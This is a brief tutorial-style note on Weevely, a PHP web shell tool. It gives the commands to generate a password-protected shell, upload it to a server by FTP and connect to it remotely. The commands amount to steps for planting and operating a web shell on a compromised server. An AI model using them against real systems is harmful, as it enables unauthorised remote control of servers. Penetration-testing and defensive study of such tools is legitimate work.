Weevely is a "weaponized" web shell designed for remote-shell access to a web server after the threat actor is able to get initial access to the server.

To create a weevely shell:
* weevely generate _password_ _path_of_shell.php_

This must then be moved to the server of choice, eg by using FTP. Once that is done, you can access the shell using a shell prompt.

* weevely http://xxx.xxx.xxx.xxx/remote_path/shell.php _password_of_choice_
<img src=https://github.com/user-attachments/assets/ea1c5cfd-b62e-4cdd-b872-cc6b2d30167a width=60%>